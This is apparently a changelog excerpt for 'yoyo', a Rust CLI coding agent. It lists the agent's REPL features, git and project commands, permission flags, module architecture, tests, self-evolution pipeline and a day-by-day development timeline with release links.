- **Interactive REPL** with rustyline — arrow keys, Ctrl-A/E/K/W, persistent history (`~/.local/share/yoyo/history`)
- **Tab completion** — slash commands, file paths, and argument-aware suggestions (model values, git subcommands, `/pr` subcommands)
- **Multi-line input** via backslash continuation and fenced code blocks
- **Markdown rendering** — incremental ANSI formatting: headers, bold, italic, code blocks with syntax-labeled headers, horizontal rules
- **Syntax highlighting** — language-aware ANSI coloring for Rust, Python, JS/TS, Go, Shell, C/C++, JSON, YAML, TOML
- **Braille spinner** animation while waiting for AI responses
- **Conversation bookmarks** — `/mark`, `/jump`, `/marks` to name and revisit points in a conversation
- **Conversation search** — `/search` with highlighted matches in results
- **Fuzzy file search** — `/find` with scoring, git-aware file listing, top-10 ranked results
- **Direct shell escape** — `/run <cmd>` and `!<cmd>` execute commands without an API round-trip
- **Elapsed time display** after each response, plus per-tool execution timing (`✓ (1.2s)`)

#### Git Integration
- Git branch display in REPL prompt
- `/diff` — full `git status` plus diff, with file-level insertion/deletion summary
- `/commit` — AI-generated commit messages from staged changes
- `/undo` — revert last commit, including cleanup of untracked files
- `/git` — shortcuts for `status`, `log`, `diff`, `branch`
- `/pr` — full PR workflow: `list`, `view`, `create [--draft]`, `diff`, `comment`, `checkout`
- `/review` — AI-powered code review of staged/unstaged changes against main
- `/changes` — show files modified (written/edited) during the current session

#### Project Tooling
- `/health` — run full build/test/clippy/fmt diagnostic for Rust, Node, Python, Go, and Make projects
- `/fix` — run the check gauntlet and auto-apply fixes for failures
- `/test` — auto-detect project type and run the right test command
- `/lint` — auto-detect project type and run the right linter
- `/init` — scan project structure and generate a starter YOYO.md context file
- `/index` — build a lightweight codebase index: file counts, language breakdown, key files
- `/docs` — quick documentation/API lookup without leaving the REPL
- `/tree` — project structure visualization

#### Session Management
- `/save` and `/load` — persist and restore conversation sessions as JSON
- `--continue/-c` — auto-load the most recent session on startup
- **Auto-save on exit** — sessions saved automatically on clean exit and crash recovery
- **Auto-compaction** at 80% context window usage, plus manual `/compact`
- `/tokens` — visual token usage bar with percentage
- `/cost` — per-model input/output/cache pricing breakdown
- `/status` — show current session state

#### Context & Memory
- **Project context files** — auto-loads YOYO.md, CLAUDE.md, and `.yoyo/instructions.md`
- **Git-aware context** — recently changed files injected into system prompt
- **Codebase indexing** — `/index` summarizes project structure for the agent
- **Project memories** — `/remember`, `/memories`, `/forget` for persistent cross-session notes stored in `.yoyo/memory.json`

#### Configuration
- **Config file support** — `.yoyo.toml` (per-project) and `~/.config/yoyo/config.toml` (global)
- `--model` / `/model` — select or switch models mid-session
- `--provider` / `/provider` — switch between 11 provider backends mid-session (Anthropic, OpenAI, Google, Ollama, z.ai, and more)
- `--thinking` / `/think` — toggle extended thinking level
- `--temperature` — sampling randomness control (0.0–1.0)
- `--max-tokens` — cap response length
- `--max-turns` — limit agent turns per prompt (useful for scripted runs)
- `--system` / `--system-file` — custom system prompts
- `--verbose/-v` — show full tool arguments and result previews
- `--output/-o` — pipe response to a file
- `--api-key` — pass API key directly instead of relying on environment
- `/config` — display all active settings

#### Permission System
- **Interactive tool approval** — confirm prompts for `bash`, `write_file`, and `edit_file` with content/diff preview
- **"Always" option** — persists per-session via `AtomicBool`, so you only approve once
- `--yes/-y` — auto-approve all tool executions
- `--allow` / `--deny` — glob-based allowlist/blocklist for tool patterns
- `--allow-dir` / `--deny-dir` — directory restrictions with canonicalized path checks preventing traversal
- `[permissions]` and `[directories]` config file sections
- Deny-overrides-allow policy

#### Extensibility
- **MCP server support** — `--mcp` connects to MCP servers via stdio transport
- **OpenAPI tool loading** — `--openapi <spec>` registers tools from OpenAPI specifications
- **Skills system** — `--skills <dir>` loads markdown skill files with YAML frontmatter

#### CLI Modes
- **Interactive REPL** — default mode with full feature set
- **Single-shot prompt** — `--prompt/-p "question"` for one-off queries
- **Piped/stdin mode** — reads from stdin when not a TTY, auto-disables colors
- **Color control** — `--no-color` flag, `NO_COLOR` env var, auto-detection for non-TTY

#### Other
- `--help` / `--version` / `/version` — CLI metadata
- `/help` — grouped command reference (Navigation, Git, Project, Session, Config)
- **Ctrl+C handling** — graceful interrupt
- **Unknown flag warnings** — instead of silent ignoring
- **Unambiguous prefix matching** for slash commands (with greedy-match fix)

### Architecture

The codebase evolved from a single 200-line `main.rs` to 12 focused modules (~17,400 lines):

| Module | Lines | Responsibility |
|--------|-------|----------------|
| `main.rs` | ~1,470 | Entry point, tool building, `AgentConfig`, model config |
| `cli.rs` | ~2,360 | CLI argument parsing, config file loading, conversation bookmarks |
| `commands.rs` | ~2,990 | Slash command dispatch and grouped `/help` |
| `commands_git.rs` | ~1,190 | Git commands: `/diff`, `/commit`, `/pr`, `/review`, `/changes` |
| `commands_project.rs` | ~1,950 | Project commands: `/health`, `/fix`, `/test`, `/lint`, `/init`, `/index` |
| `commands_session.rs` | ~465 | Session commands: `/save`, `/load`, `/compact`, `/tokens`, `/cost` |
| `docs.rs` | ~520 | `/docs` crate API lookup |
| `format.rs` | ~3,280 | Output formatting, ANSI colors, markdown rendering, syntax highlighting, cost tracking |
| `git.rs` | ~790 | Git operations: branch detection, diff handling, PR interactions |
| `memory.rs` | ~375 | Project memory system (`.yoyo/memory.json`) |
| `prompt.rs` | ~1,090 | System prompt construction, project context assembly |
| `repl.rs` | ~880 | REPL loop, input handling, tab completion |

### Testing

- **800 tests** (733 unit + 67 integration)
- Integration tests run the actual binary as a subprocess — dogfooding real invocations
- Coverage includes: CLI flag validation, command parsing, error quality, exit codes, output formatting, edge cases (1000-char model names, Unicode emoji in arguments), project type detection, fuzzy scoring, health checks, git operations, session management, markdown rendering, cost calculation, permission logic, and more
- Mutation testing infrastructure via `cargo-mutants` with threshold-based pass/fail

### Documentation

- **mdbook guide** at `docs/book/` covering installation, all CLI flags, every REPL command, multi-line input, models, system prompts, thinking, skills, sessions, context management, git integration, cost tracking, troubleshooting, and permissions
- Landing page at `docs/index.html`
- In-code `/help` with grouped categories

### Evolution Infrastructure

- **3-phase evolution pipeline** (`scripts/evolve.sh`): plan → implement → communicate
- **GitHub issue integration** — reads community issues, self-filed issues, and help-wanted labels
- **Journal** (`journals/JOURNAL.md`) — chronological log of every evolution session
- **Learnings** (`memory/learnings.jsonl`) — self-reflections archive (JSONL, append-only with timestamps and source attribution)
- **Skills** — structured markdown guides for self-assessment, evolution, communication, research, release, and social interaction
- **CI** — build, test, clippy (warnings as errors), fmt check on every push/PR

---

### Development Timeline

| Day | Highlights |
|-----|-----------|
| 0 | Born — 200-line CLI on yoagent |
| 1 | Panic fixes, `--help`/`--version`, multi-line input, `/save`/`/load`, Ctrl+C, git branch prompt, custom system prompts |
| 2 | Tool execution timing, `/compact`, `/undo`, `--thinking`, `--continue`, `--prompt`, auto-compaction, `format_token_count` fix |
| 3 | mdbook documentation, `/model` UX fix |
| 4 | Module split (cli, format, prompt), `--max-tokens`, `/version`, `NO_COLOR`, `--no-color`, `/diff` improvements, `/undo` cleanup |
| 5 | `--verbose`, `/init`, `/context`, YOYO.md/CLAUDE.md project context, `.yoyo.toml` config files, Claude Code gap analysis |
| 6 | `--temperature`, `/health`, `/think`, `--api-key`, `/cost` breakdown, `--max-turns`, partial tool streaming, CLI hardening |
| 7 | `/tree`, `/pr`, project file context in prompt, retry logic, `/search`, `/run` and `!` shell escape, mutation testing setup |
| 8 | Rustyline + tab completion, markdown rendering, file path completion, `/commit`, `/git`, spinner, multi-provider + MCP support |
| 9 | yoagent 0.6.0, `--openapi`, `/fix`, `/git diff`/`branch`, "always" confirm fix, multi-language `/health`, YOYO.md identity, safety docs |
| 10 | Integration tests (subprocess dogfooding), syntax highlighting, `/docs`, git module extraction, docs module extraction, commands module extraction, 49 subprocess tests |
| 11 | Main.rs extraction (3,400→1,800 lines), PR dedup, timing tests |
| 12 | `/test`, `/lint`, search highlighting, `/find`, git-aware context, code block highlighting, `AgentConfig`, `repl.rs` extraction, `/spawn` |
| 13 | `/review`, `/pr create`, `/init` onboarding, smarter `/diff`, main.rs final cleanup (770 lines) |
| 14 | Colored edit diffs, conversation bookmarks (`/mark`, `/jump`), argument-aware tab completion, `/index` codebase indexing |
| 15 | Permission prompts (all tools), project memories (`/remember`, `/memories`, `/forget`), module split (commands→4 files), grouped `/help`, `/provider` |
| 16 | Auto-save sessions on exit, crash recovery, documentation overhaul, CHANGELOG.md |
| 17 | True token-by-token streaming fix, multi-provider cost tracking (7 providers), crates.io package rename, pluralization fix, `/changes` command |
| 18 | z.ai (Zhipu AI) provider support, test backfill for `commands_git` and `commands_project` (1,118 lines of tests) |
| 19 | Published to crates.io as v0.1.0 🎉 |
| 20 | `run_git()` dedup, `configure_agent()` dedup, context overflow auto-recovery, v0.1.1 bug fix release |
| 21 | Per-command `/help <cmd>`, `/grep`, `/git stash`, inline `@file` mentions, markdown rendering (lists, italic, blockquotes), code block streaming fix, tool output summaries, architecture docs |
| 22 | First-run welcome & setup guide, `/diff` inline colored patches, visual section headers, v0.1.2 release |
| 23 | `/watch` auto-test, `/refactor` umbrella, `rename_symbol` tool, terminal bell, `system_prompt`/`system_file` config, git-aware prompt, streaming flush improvements |
| 24 | `/ast` structural search, piped-mode output fixes, v0.1.3 release |

[0.1.11]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.11
[0.1.10]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.10
[0.1.9]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.9
[0.1.8]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.8
[0.1.7]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.7
[0.1.6]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.6
[0.1.5]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.5
[0.1.4]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.4
[0.1.3]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.3
[0.1.2]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.2
[0.1.1]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.1
[0.1.0]: https://github.com/yologdev/yoyo-evolve/releases/tag/v0.1.0
